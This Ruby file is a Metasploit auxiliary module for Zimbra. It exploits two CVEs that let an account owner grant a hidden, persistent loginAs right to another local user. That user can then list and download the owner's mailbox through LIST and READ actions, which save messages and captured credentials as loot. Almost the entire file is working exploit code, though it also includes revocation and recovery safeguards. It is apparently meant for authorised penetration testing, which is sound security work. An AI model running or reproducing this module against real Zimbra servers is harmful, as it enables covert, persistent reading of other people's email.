# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'csv'
require 'msf/core/exploit/remote/http/zimbra/mailbox'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::Zimbra::Mailbox
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  RECOVERY_RECEIPT_ERROR = 'Unable to save the loginAs recovery receipt; no permission change was submitted'
  EXPECTED_REVOKE_UUIDS = {
    'EXPECTED_OWNER_UUID' => :victim_uuid,
    'EXPECTED_GRANTEE_UUID' => :grantee_uuid
  }.freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra Unrestricted loginAs Delegation',
        'Description' => %q{
          CVE-2026-50054 and CVE-2026-137843 let an account owner grant the
          registered loginAs right to another local user. The right gives the
          grantee persistent full mailbox access from the grantee's own session
          and is not shown by the web client's Delegates page.

          CVE-2026-50054 affects the account-namespace GrantRightsRequest handler
          and was fixed in 10.1.20. CVE-2026-137843 affects the separate
          mail-namespace GrantPermissionRequest handler, which still accepts the
          right. That handler is affected from 10.1.0 through 10.1.22 and was
          removed in 10.1.23. The module was tested on 10.1.16, 10.1.21, and 10.1.22.

          GRANT models temporary owner-session control and refuses allow or
          deny entries visible at preflight. Coordinate exclusive ACL access
          because Zimbra has no conditional revoke or per-write ACE identity. LIST and READ use only the
          grantee's credentials after an existing grant. REVOKE removes an
          explicitly selected grant with owner authority.
        },
        'Author' => [
          'Crypto-Cat' # Discovery, research, PoC, and module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-50054'],
          ['CVE', '2026-137843'],
          ['URL', 'https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50054.md'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-137843.md']
        ],
        'DefaultOptions' => {
          'RPORT' => 443,
          'SSL' => true
        },
        'Actions' => [
          ['GRANT', { 'Description' => 'Create a persistent loginAs grant with owner authority' }],
          ['LIST', { 'Description' => 'List messages through an existing loginAs grant' }],
          ['READ', { 'Description' => 'Retrieve one raw message through an existing loginAs grant' }],
          ['REVOKE', { 'Description' => 'Remove the selected loginAs grant with owner authority' }]
        ],
        'DefaultAction' => 'GRANT',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [], # This auxiliary module does not create a payload session.
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES, ACCOUNT_LOCKOUTS]
        }
      )
    )

    register_options(
      [
        OptString.new('USERNAME', [true, 'Local grantee account']),
        OptString.new('PASSWORD', [false, 'Grantee password; required by LIST and READ']),
        OptString.new('VICTIM', [true, 'Account that owns the grant and delegated mailbox']),
        OptString.new('VICTIM_PASSWORD', [false, 'Owner password; required by GRANT and REVOKE']),
        OptString.new('EXPECTED_OWNER_UUID', [false, 'Expected owner UUID from the recovery receipt; set both expected UUIDs'], conditions: ['ACTION', '==', 'REVOKE']),
        OptString.new('EXPECTED_GRANTEE_UUID', [false, 'Expected grantee UUID from the recovery receipt; set both expected UUIDs'], conditions: ['ACTION', '==', 'REVOKE']),
        OptEnum.new('GRANT_API', [true, 'Grant/revoke handler selection', 'AUTO', %w[AUTO ACCOUNT LEGACY_MAIL]]),
        OptString.new('QUERY', [true, 'Zimbra mailbox query for LIST', 'in:inbox'], conditions: ['ACTION', '==', 'LIST']),
        OptInt.new('MAX_ITEMS', [true, 'Maximum message summaries returned by LIST', 20], conditions: ['ACTION', '==', 'LIST']),
        OptString.new('ITEM_ID', [false, 'Numeric or UUID-prefixed owner message ID required by READ'], conditions: ['ACTION', '==', 'READ']),
        OptBool.new('REVOKE_AFTER', [true, 'Attempt revocation of an acknowledged new GRANT', false], conditions: ['ACTION', '==', 'GRANT'])
      ]
    )
  end

  def check
    # check_simple invokes cleanup on this same instance. A check must never
    # authorize a deferred ACL write from an earlier execution.
    @grant_cleanup_authorized = false
    @soap_service = nil
    @checked_grant_api = nil
    reason = option_error
    return Msf::Exploit::CheckCode::Unknown(reason) if reason

    context = owner_action? ? prepare_owner_context : prepare_grantee_context
    return check_code_for_context(context) unless context[:status] == :success

    if action.name == 'REVOKE'
      reason = revoke_identity_error(context)
      return Msf::Exploit::CheckCode::Unknown(reason) if reason
    end

    if owner_action?
      permission = permission_state(context)
      return check_code_for_context(permission) unless permission[:status] == :success
      return Msf::Exploit::CheckCode::Unknown('A matching loginAs deny entry already exists') if permission[:deny]

      if action.name == 'REVOKE'
        api = selected_api(context[:version])
        if grant_path_state(context[:version], api) == :fixed
          return Msf::Exploit::CheckCode::Safe(fixed_path_reason(context[:version], api, grant: false))
        end
        unless permission[:allow]
          return Msf::Exploit::CheckCode::Detected('Zimbra SOAP was identified, but the selected loginAs grant is absent; revocation has not been attempted')
        end

        return Msf::Exploit::CheckCode::Detected('The selected loginAs grant exists; revocation has not been attempted')
      end
      return Msf::Exploit::CheckCode::Unknown('The selected loginAs grant already exists and will be preserved') if permission[:allow]

      api = selected_api(context[:version])
      @checked_grant_api = api
      case grant_path_state(context[:version], api)
      when :affected
        Msf::Exploit::CheckCode::Appears(
          "#{grant_request_name(api)} is within its known affected range#{version_suffix(context[:version])}"
        )
      when :fixed
        Msf::Exploit::CheckCode::Safe(
          fixed_path_reason(context[:version], api, grant: true)
        )
      else
        Msf::Exploit::CheckCode::Detected(
          "Zimbra SOAP, owner authority, grantee resolution and clean grant state were verified#{version_suffix(context[:version])}"
        )
      end
    else
      access = delegated_search(context, limit: 1)
      if access[:status] == :success
        Msf::Exploit::CheckCode::Detected("#{context[:grantee]} can access #{context[:victim]}'s mailbox; the existing grant's origin was not tested")
      else
        Msf::Exploit::CheckCode::Unknown("Delegated mailbox access was not demonstrated: #{result_reason(access)}")
      end
    end
  ensure
    zimbra_close_sessions
  end

  def run
    @grant_cleanup_authorized = false
    @soap_service = nil
    validate_options!
    if @pending_revoke
      fail_with(Failure::BadConfig, "A previous loginAs revocation is indeterminate; obtain server-side evidence that the original request finished before further ACL changes. Recovery receipt: #{@pending_revoke}")
    end
    if @created_grant && !@created_grant[:acknowledged]
      fail_with(Failure::BadConfig, "A previous loginAs grant is indeterminate; obtain server-side evidence that the original request finished before using a fresh module instance for recovery. Recovery receipt: #{@created_grant[:receipt]}")
    end
    if @created_grant && action.name != 'REVOKE'
      fail_with(Failure::BadConfig, "A previous loginAs grant requires explicit recovery before another action can run; use a fresh module instance with ACTION REVOKE and both EXPECTED_OWNER_UUID and EXPECTED_GRANTEE_UUID from the receipt if removal is intended. Recovery receipt: #{@created_grant[:receipt]}")
    end
    case action.name
    when 'GRANT'
      @grant_cleanup_authorized = true
      run_grant
    when 'LIST'
      run_list
    when 'READ'
      run_read
    when 'REVOKE'
      run_revoke
    end
  ensure
    finish_owned_sessions
  end

  def report_vuln(opts = {})
    # AutoCheck supplies all module references. Scope its version-based finding
    # to the handler that check actually assessed, using the same record name
    # as the later mutation proof.
    if opts[:check_code] && @checked_grant_api
      opts = opts.merge(name: vulnerability_name(@checked_grant_api), refs: vulnerability_references(@checked_grant_api), info: opts[:check_code].message)
    end
    service = opts[:service] || @soap_service
    super(opts.merge(service: service))
  end

  def cleanup
    # Framework cleanup also follows checks and failed LIST/READ runs. Only the
    # GRANT execution that created this state authorizes automatic revocation.
    cleanup_created_grant if @created_grant && @grant_cleanup_authorized && action.name == 'GRANT'
  ensure
    begin
      finish_owned_sessions
    ensure
      super
    end
  end

  private

  def finish_owned_sessions
    # run_grant has completed its permitted recovery attempts. A retained grant
    # receipt requires explicit recovery; a later check must not replay it.
    @grant_cleanup_authorized = false
    zimbra_close_sessions
  end

  def owner_action?
    %w[GRANT REVOKE].include?(action.name)
  end

  def option_error
    %w[USERNAME VICTIM].each do |option|
      reason = zimbra_account_name_error(datastore[option], option)
      return reason if reason
      return "#{option} must contain at most 320 bytes" if zimbra_xml_string(datastore[option]).bytesize > 320
    end
    return 'VICTIM must differ from USERNAME' if zimbra_xml_string(datastore['VICTIM']).casecmp?(zimbra_xml_string(datastore['USERNAME']))

    required_password = owner_action? ? 'VICTIM_PASSWORD' : 'PASSWORD'
    %w[PASSWORD VICTIM_PASSWORD].each do |option|
      value = datastore[option]
      return "#{option} is required for this action" if option == required_password && (value.nil? || value.empty?)
      return "#{option} cannot be represented in XML 1.0" if value && !zimbra_xml_string(value)
    end

    if action.name == 'REVOKE'
      expected = EXPECTED_REVOKE_UUIDS.keys.reject { |option| datastore[option].to_s.empty? }
      if expected.length == 1
        return 'EXPECTED_OWNER_UUID and EXPECTED_GRANTEE_UUID must be set together for recovery'
      end

      expected.each do |option|
        return "#{option} must be a valid account UUID" unless datastore[option].to_s.match?(ACCOUNT_UUID_PATTERN)
      end
    end
    if action.name == 'LIST'
      return 'MAX_ITEMS must be between 1 and 1,000' unless datastore['MAX_ITEMS'].between?(1, 1000)

      query = zimbra_xml_string(datastore['QUERY'])
      return 'QUERY must contain nonempty XML 1.0 text' if query.nil? || query.empty?
      return 'QUERY must contain at most 1,024 bytes' if query.bytesize > 1024
    end

    if action.name == 'READ' && !datastore['ITEM_ID'].to_s.match?(MAILBOX_ITEM_ID_PATTERN)
      return 'ITEM_ID must be a numeric ID or the composite ID returned by LIST'
    end

    nil
  end

  def validate_options!
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
  end

  def prepare_owner_context
    authentication = zimbra_session_authenticate(datastore['VICTIM'], datastore['VICTIM_PASSWORD'])
    return authentication unless authentication[:status] == :success

    record_authentication(datastore['VICTIM'], datastore['VICTIM_PASSWORD'], authentication)

    owner = zimbra_get_info(authentication[:token])
    return owner unless owner[:status] == :success
    unless zimbra_account_uuid?(owner[:id])
      return owner.merge(status: :malformed, reason: 'GetInfoResponse omitted a valid owner account UUID; no permission operation was attempted')
    end

    report_soap_service(owner[:version])

    grantee = zimbra_account_info(authentication[:token], datastore['USERNAME'])
    return grantee.merge(reason: "Unable to resolve USERNAME: #{result_reason(grantee)}") unless grantee[:status] == :success
    return { status: :bad_config, reason: 'VICTIM and USERNAME resolve to the same account' } if grantee[:name].casecmp?(owner[:name])

    {
      status: :success,
      token: authentication[:token],
      victim: owner[:name],
      victim_uuid: owner[:id],
      grantee: grantee[:name],
      grantee_uuid: grantee[:id],
      version: owner[:version]
    }
  end

  def prepare_grantee_context
    authentication = zimbra_session_authenticate(datastore['USERNAME'], datastore['PASSWORD'])
    return authentication unless authentication[:status] == :success

    record_authentication(datastore['USERNAME'], datastore['PASSWORD'], authentication)

    grantee = zimbra_get_info(authentication[:token])
    return grantee unless grantee[:status] == :success

    report_soap_service(grantee[:version])

    victim = zimbra_account_info(authentication[:token], datastore['VICTIM'])
    return victim.merge(reason: "Unable to resolve VICTIM: #{result_reason(victim)}") unless victim[:status] == :success
    return { status: :bad_config, reason: 'VICTIM and USERNAME resolve to the same account' } if victim[:name].casecmp?(grantee[:name])

    {
      status: :success,
      token: authentication[:token],
      victim: victim[:name],
      victim_uuid: victim[:id],
      grantee: grantee[:name],
      grantee_uuid: grantee[:id],
      version: grantee[:version]
    }
  end

  def run_grant
    @created_grant = nil
    @grant_succeeded = false
    context = prepare_owner_context
    fail_for_context!(context, 'prepare the grant') unless context[:status] == :success

    before = permission_state(context)
    fail_for_context!(before, 'read the existing permission state') unless before[:status] == :success
    fail_with(Failure::BadConfig, 'A matching loginAs deny entry exists and was left unchanged') if before[:deny]
    fail_with(Failure::BadConfig, 'A matching loginAs allow entry already exists and was left unchanged') if before[:allow]

    api = selected_api(context[:version])
    # Save recovery details before a request that may commit without returning.
    receipt = store_permission_recovery(context, api, grant: true, preflight: before)
    fail_with(Failure::BadConfig, RECOVERY_RECEIPT_ERROR) unless receipt

    @created_grant = { context: context, api: api, target: cleanup_target, receipt: receipt, acknowledged: false }
    result = mutate_permission(context, api, grant: true)
    if result[:status] == :access_denied && result[:fault_code] == 'service.PERM_DENIED'
      # Both handlers reject this right before reaching the ACL writer.
      @created_grant = nil
    end
    fail_for_context!(result, "apply #{grant_request_name(api)}") unless result[:status] == :success
    unless result[:changed]
      @created_grant = nil
      fail_with(Failure::BadConfig, 'The handler reported no changed loginAs ACE; a concurrent grant was left unchanged')
    end
    @created_grant[:acknowledged] = true

    after = permission_state(context)
    fail_for_context!(after, 'verify the created loginAs grant') unless after[:status] == :success
    unless after[:allow] && !after[:deny]
      fail_with(Failure::UnexpectedReply, 'The exact loginAs allow entry was absent or accompanied by a deny entry after the grant')
    end

    proof = "Verified persistent loginAs grant from #{context[:victim]} to #{context[:grantee]} via #{grant_request_name(api)}"
    if zimbra_xml_string(datastore['PASSWORD']).present?
      delegated = prepare_grantee_context
      fail_for_context!(delegated, 'authenticate the grantee after the grant') unless delegated[:status] == :success
      unless delegated[:victim_uuid]&.casecmp?(context[:victim_uuid]) && delegated[:grantee_uuid]&.casecmp?(context[:grantee_uuid])
        fail_with(Failure::UnexpectedReply, 'The account UUIDs changed before fresh-session verification; delegated access to the granted mailbox was not demonstrated')
      end
      access = delegated_search(delegated, limit: 1)
      fail_for_context!(access, 'verify delegated mailbox access') unless access[:status] == :success
      proof = "#{proof}; fresh grantee session accessed the owner mailbox"
    end

    print_good(proof)
    report_confirmation(proof, api)
    @grant_succeeded = true
  ensure
    if @created_grant && (!@grant_succeeded || datastore['REVOKE_AFTER'])
      cleanup_complete = cleanup_created_grant
      if @grant_succeeded && datastore['REVOKE_AFTER'] && !cleanup_complete
        fail_with(Failure::UnexpectedReply, 'The grant succeeded but requested loginAs cleanup could not be verified')
      end
    end
    @created_grant = nil if @grant_succeeded && !datastore['REVOKE_AFTER']
  end

  def run_revoke
    context = prepare_owner_context
    fail_for_context!(context, 'prepare the revocation') unless context[:status] == :success
    reason = revoke_identity_error(context)
    fail_with(Failure::BadConfig, reason) if reason

    before = permission_state(context)
    fail_for_context!(before, 'read the existing permission state') unless before[:status] == :success
    fail_with(Failure::BadConfig, 'A matching loginAs deny entry exists and was left unchanged') if before[:deny]
    fail_with(Failure::NotFound, 'The matching loginAs allow entry does not exist') unless before[:allow]

    api = selected_api(context[:version])
    result = revoke_permission(context, api, preflight: before)
    fail_for_context!(result, "apply #{revoke_request_name(api)}; revocation is unconfirmed") unless result[:status] == :success
    after = permission_state(context)
    unless after[:status] == :success && !after[:allow]
      fail_for_context!(after, 'verify loginAs revocation') unless after[:status] == :success
      fail_with(Failure::UnexpectedReply, 'The exact loginAs entry remains after revocation')
    end

    if @created_grant && @created_grant[:target] == cleanup_target &&
       EXPECTED_REVOKE_UUIDS.values.all? { |key| context[key]&.casecmp?(@created_grant[:context][key]) }
      @created_grant = nil
    end
    print_good("Verified loginAs revocation for #{context[:grantee]} on #{context[:victim]}")
  end

  # Recovery names may have been reassigned. Pin the resolved identities before
  # using the owner token and grantee UUID for the permission request.
  def revoke_identity_error(context)
    if @created_grant
      unless @created_grant[:target] == cleanup_target
        return 'The pending loginAs grant belongs to different target settings; use its recorded target for recovery'
      end

      recorded = @created_grant[:context] || {}
      EXPECTED_REVOKE_UUIDS.each_value do |key|
        unless zimbra_account_uuid?(recorded[key]) && context[key]&.casecmp?(recorded[key])
          identity = key == :victim_uuid ? 'owner' : 'grantee'
          return "The resolved account UUID does not match the pending grant's #{identity} UUID; no revocation was attempted"
        end
      end
    end

    EXPECTED_REVOKE_UUIDS.each do |option, key|
      expected = datastore[option].to_s
      next if expected.empty?

      unless context[key]&.casecmp?(expected)
        return "The resolved account UUID does not match #{option}; no revocation was attempted"
      end
    end
    nil
  end

  def run_list
    context = prepare_grantee_context
    fail_for_context!(context, 'prepare delegated access') unless context[:status] == :success

    result = delegated_search(context, limit: datastore['MAX_ITEMS'], query: zimbra_xml_string(datastore['QUERY']))
    fail_for_context!(result, 'list the delegated mailbox') unless result[:status] == :success

    table = Rex::Text::Table.new(
      'Header' => "#{context[:victim]} message summaries",
      'Indent' => 1,
      'Columns' => %w[Id Folder From Subject]
    )
    result[:messages].each { |message| table << message.values_at(:id, :folder, :from, :subject) }
    print_line(table.to_s)

    # Quoting alone does not stop a spreadsheet from evaluating a cell. Keep
    # the console values intact and mark formula-like CSV fields as text.
    csv = CSV.generate(force_quotes: true) do |output|
      output << table.columns
      table.rows.each do |row|
        output << row.map do |field|
          value = field.to_s
          value.match?(/\A[[:space:]\x00-\x1f\x7f\uFEFF]*[=+\-@\uFF1D\uFF0B\uFF0D\uFF20]/) ? "'#{value}" : value
        end
      end
    end

    proof = "#{context[:grantee]} listed #{context[:victim]}'s mailbox through loginAs"
    path = store_loot(
      'zimbra.loginas.messages', 'text/csv', rhost, csv,
      'zimbra_loginas_messages.csv', proof, @soap_service
    )
    print_good("Message summaries saved to #{path}")
  end

  def run_read
    context = prepare_grantee_context
    fail_for_context!(context, 'prepare delegated access') unless context[:status] == :success

    result = delegated_message(context, datastore['ITEM_ID'])
    fail_for_context!(result, "read delegated message #{datastore['ITEM_ID']}") unless result[:status] == :success

    proof = "#{context[:grantee]} read message #{datastore['ITEM_ID']} from #{context[:victim]}'s mailbox through loginAs"
    path = store_loot(
      'zimbra.loginas.message', 'message/rfc822', rhost, result[:data],
      "zimbra_loginas_message_#{datastore['ITEM_ID']}.eml", proof, @soap_service
    )
    print_good("Delegated message saved to #{path}")
  end

  def cleanup_created_grant
    if @pending_revoke
      print_warning("The revoke outcome is indeterminate; obtain server-side evidence that the original request finished before further ACL changes. Recovery receipt: #{@pending_revoke}")
      return false
    end

    unless @created_grant[:target] == cleanup_target
      print_warning('The pending loginAs grant belongs to different target settings; restore those settings or revoke that grant manually')
      return false
    end

    unless @created_grant[:acknowledged]
      # An absent ACE cannot prove that an unacknowledged write has finished.
      # An observed ACE cannot prove that our write created it, either.
      print_warning("The grant outcome is indeterminate; obtain server-side evidence that the original request finished, then inspect the ACL and use a fresh module instance for recovery. Recovery receipt: #{@created_grant[:receipt]}")
      return false
    end

    context = @created_grant[:context]
    api = @created_grant[:api]
    current = permission_state(context)
    if current[:status] == :success && !current[:allow]
      @created_grant = nil
      return true
    end

    unless current[:status] == :success && current[:allow]
      print_warning("Could not determine whether the created loginAs grant needs cleanup: #{result_reason(current)}")
      return false
    end

    print_status("Revoking the acknowledged loginAs grant with #{revoke_request_name(api)}")
    result = revoke_permission(context, api, preflight: current)
    unless result[:status] == :success
      print_warning("loginAs revocation was not acknowledged: #{result_reason(result)}. Inspect the ACL after the request settles")
      return false
    end

    after = permission_state(context)
    if after[:status] == :success && !after[:allow]
      print_good('Verified removal of the selected loginAs allow entry')
      @created_grant = nil
      true
    else
      print_warning("Selected loginAs grant remains or could not be checked: #{result_reason(after)}")
      false
    end
  end

  def revoke_permission(context, api, preflight:)
    # Absence at readback cannot establish that a timed-out revoke has finished.
    # Keep its receipt across cleanup/reuse so a delayed request cannot silently
    # remove an identical grant restored after we reported completion.
    receipt = store_permission_recovery(context, api, grant: false, preflight: preflight)
    return { status: :bad_config, reason: RECOVERY_RECEIPT_ERROR } unless receipt

    @pending_revoke = receipt
    result = mutate_permission(context, api, grant: false)
    if result[:status] == :success || (result[:status] == :access_denied && result[:fault_code] == 'service.PERM_DENIED')
      @pending_revoke = nil
    end
    result
  end

  def store_permission_recovery(context, api, grant:, preflight:)
    # This immutable receipt describes the attempted operation, not its outcome.
    # Never persist owner/grantee passwords or authentication tokens here.
    record = {
      module: fullname, created_at: Time.now.utc.iso8601,
      target: { rhost: rhost, rport: rport, ssl: ssl, vhost: vhost, target_uri: target_uri.path },
      owner: { name: context[:victim], id: context[:victim_uuid] },
      grantee: { name: context[:grantee], id: context[:grantee_uuid] },
      right: 'loginAs', operation: grant ? 'grant' : 'revoke', grant_api: api, revoke_after: datastore['REVOKE_AFTER'],
      preflight: preflight.slice(:allow, :deny),
      recovery: 'Obtain server-side evidence that the original request finished; an ACL read or elapsed time is insufficient. ' \
                'Then inspect the owner ACL. If removal is intended, use a fresh module instance with ACTION REVOKE, ' \
                'set EXPECTED_OWNER_UUID to owner.id and EXPECTED_GRANTEE_UUID to grantee.id from this receipt, and configure these accounts. ' \
                'On Zimbra 10.1.23 or later, both supported mutation handlers are fixed; have an administrator remove the grant identified by the recorded owner and grantee UUIDs instead. ' \
                'If request completion cannot be established, retain this receipt and treat the outcome as unresolved.'
    }
    path = store_loot(
      'zimbra.loginas.recovery', 'application/json', rhost, JSON.pretty_generate(record),
      'zimbra_loginas_recovery.json', "loginAs #{grant ? 'grant' : 'revoke'} attempt and recovery details", @soap_service
    )
    raise IOError, 'Recovery receipt writer returned no path' unless path.is_a?(String) && !path.empty?

    print_status("#{grant ? 'Grant' : 'Revoke'} recovery receipt saved to #{path}")
    path
  rescue SystemCallError, IOError => e
    elog('Unable to save the loginAs recovery receipt', error: e)
    nil
  end

  def cleanup_target
    [rhost, rport, ssl, vhost, target_uri.path]
  end

  def selected_api(version)
    return datastore['GRANT_API'] unless datastore['GRANT_API'] == 'AUTO'

    version && version >= Rex::Version.new('10.1.20') ? 'LEGACY_MAIL' : 'ACCOUNT'
  end

  def grant_path_state(version, api)
    return :unknown unless version

    if api == 'ACCOUNT'
      return :affected if version.between?(Rex::Version.new('10.1.16'), Rex::Version.new('10.1.19'))
      return :fixed if version >= Rex::Version.new('10.1.20')
    else
      return :affected if version.between?(Rex::Version.new('10.1.0'), Rex::Version.new('10.1.22'))
      return :fixed if version >= Rex::Version.new('10.1.23')
    end

    :unknown
  end

  def fixed_path_reason(version, api, grant:)
    request = grant ? grant_request_name(api) : revoke_request_name(api)
    if api == 'ACCOUNT' && grant_path_state(version, 'LEGACY_MAIL') == :affected
      return "#{request} rejects loginAs on #{version}; select LEGACY_MAIL to #{grant ? 'assess the incomplete fix' : 'remove the grant'}"
    end

    "#{request} cannot change loginAs on #{version}; both module-supported handlers are fixed. Existing grants require administrator recovery"
  end

  def grant_request_name(api)
    zimbra_loginas_request_name(api, grant: true)
  end

  def revoke_request_name(api)
    zimbra_loginas_request_name(api, grant: false)
  end

  def permission_state(context)
    zimbra_loginas_permission_state(auth_token: context[:token], grantee: context[:grantee], grantee_id: context[:grantee_uuid])
  end

  def mutate_permission(context, api, grant:)
    zimbra_set_loginas_permission(auth_token: context[:token], grantee: context[:grantee], grantee_id: context[:grantee_uuid], api: api, grant: grant)
  end

  def delegated_search(context, limit:, query: 'in:inbox')
    zimbra_mailbox_search(auth_token: context[:token], account_name: context[:victim], account_id: context[:victim_uuid], limit: limit, query: query)
  end

  def delegated_message(context, item_id)
    zimbra_mailbox_message(auth_token: context[:token], account_name: context[:victim], account_id: context[:victim_uuid], item_id: item_id)
  end

  def fail_for_context!(result, operation)
    reason = result_reason(result)
    case result[:status]
    when :unreachable
      fail_with(Failure::Unreachable, "Unable to #{operation}: #{reason}")
    when :auth_failed, :authentication_incomplete, :access_denied
      fail_with(Failure::NoAccess, "Unable to #{operation}: #{reason}")
    when :not_found
      fail_with(Failure::NotFound, "Unable to #{operation}: #{reason}")
    when :bad_config
      fail_with(Failure::BadConfig, "Unable to #{operation}: #{reason}")
    else
      fail_with(Failure::UnexpectedReply, "Unable to #{operation}: #{reason}")
    end
  end

  def check_code_for_context(result)
    Msf::Exploit::CheckCode::Unknown(result_reason(result))
  end

  def result_reason(result)
    result[:reason].presence || result[:status].to_s
  end

  def record_authentication(username, password, authentication)
    service = report_soap_service
    service_data = {
      origin_type: :service,
      address: rhost,
      port: rport,
      service_name: 'zimbra-soap',
      protocol: 'tcp',
      access_level: 'user'
    }
    service_data[:service_id] = service.id if service
    store_valid_credential(
      user: zimbra_xml_string(username), private: zimbra_xml_string(password), private_type: :password,
      proof: authentication[:http_code], service_data: service_data
    )
  end

  def vulnerability_name(api)
    "Zimbra Unrestricted loginAs Delegation (#{grant_request_name(api)})"
  end

  def vulnerability_references(api)
    cve = api == 'ACCOUNT' ? '2026-50054' : '2026-137843'
    references.reject { |ref| ref.ctx_id == 'CVE' && ref.ctx_val != cve }
  end

  def report_confirmation(proof, api)
    service = @soap_service || report_soap_service(nil)
    report_vuln(
      host: rhost, name: vulnerability_name(api), refs: vulnerability_references(api), info: proof,
      details: { key: { src: fullname }, src: fullname, proof: proof }, service: service
    )
  end

  def report_soap_service(version = nil)
    common = { host: rhost, port: rport, proto: 'tcp' }
    tcp = common.merge(name: 'tcp', parents: nil)
    web = ssl ? common.merge(name: 'https', parents: common.merge(name: 'ssl', parents: tcp)) : common.merge(name: 'http', parents: tcp)
    info = 'Zimbra SOAP API'
    info = "#{info} #{version}" if version.present?
    @soap_service = report_service(
      common.merge(
        name: 'zimbra-soap', info: info,
        resource: { uri: normalize_uri(target_uri.path, 'service', 'soap') }, parents: web
      )
    )
  end

  def version_suffix(version)
    version.present? ? " on #{version}" : ''
  end
end
